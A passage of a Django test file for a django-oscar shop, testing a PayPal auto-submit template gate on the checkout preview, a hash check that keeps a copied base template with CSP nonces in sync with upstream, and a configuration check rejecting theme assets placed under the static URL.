        source = ('{% load integrations_tags %}{% with paypal_object_str="x" checkout_paypal_auto_submit=True %}'
                  '{% paypal_auto_submit as go %}{{ go }}{% endwith %}')
        request = RequestFactory().get('/')
        context = Context({})
        context.request = request
        self.assertEqual(Template(source).render(context), 'False')
        request.checkout_paypal_auto_submit = True
        self.assertEqual(Template(source).render(context), 'True')

    def test_view_sets_the_flag_only_for_a_paypal_capture(self):
        from apps.checkout.views import paypal_auto_submit
        self.assertTrue(paypal_auto_submit(stripe_token=False, paypal_object_str='{"id": "ACME-TEST"}'))
        self.assertFalse(paypal_auto_submit(stripe_token='tok_acme_test', paypal_object_str='{"id": "ACME-TEST"}'))
        self.assertFalse(paypal_auto_submit(stripe_token=False, paypal_object_str=False))

    def test_preview_template_uses_the_gate(self):
        from django.conf import settings
        source = (Path(settings.BASE_DIR) / 'templates/oscar/checkout/preview.html').read_text()
        self.assertIn('{% paypal_auto_submit as auto_submit %}', source)
        self.assertIn('{% if auto_submit %}', source)


class UpstreamBaseTemplateTests(SimpleTestCase):
    def test_upstream_oscar_base_is_the_version_templates_oscar_base_was_copied_from(self):
        import oscar
        path = Path(oscar.__file__).parent / 'templates' / 'oscar' / 'base.html'
        digest = hashlib.sha256(path.read_bytes()).hexdigest()
        self.assertEqual(digest, UPSTREAM_OSCAR_BASE_SHA256,
                         "django-oscar's oscar/base.html changed upstream. templates/oscar/base.html is a full copy of "
                         'it (with the CSP nonce on its inline scripts and {% scriptblock onbodyload %}): re-sync it '
                         'with the new upstream file, keep the nonces, then update UPSTREAM_OSCAR_BASE_SHA256.')


class AssetOverlapCheckTests(StoreCspTestCase):
    def test_theme_assets_under_static_fail_the_check_and_the_policy(self):
        self.assertEqual(check_theme_assets_outside_static(None), [])
        for asset_url, static_url in (('/static/themes/', '/static/'),
                                      ('https://cdn.example.test/static/t/', 'https://cdn.example.test/static/')):
            with self.subTest(asset_url=asset_url), override_settings(THEME_ASSET_URL=asset_url,
                                                                     STATIC_URL=static_url):
                self.assertEqual([e.id for e in check_theme_assets_outside_static(None)], ['integrations.E002'])
                with self.assertRaises(ImproperlyConfigured):
                    self.store_policy(user=self.staff)
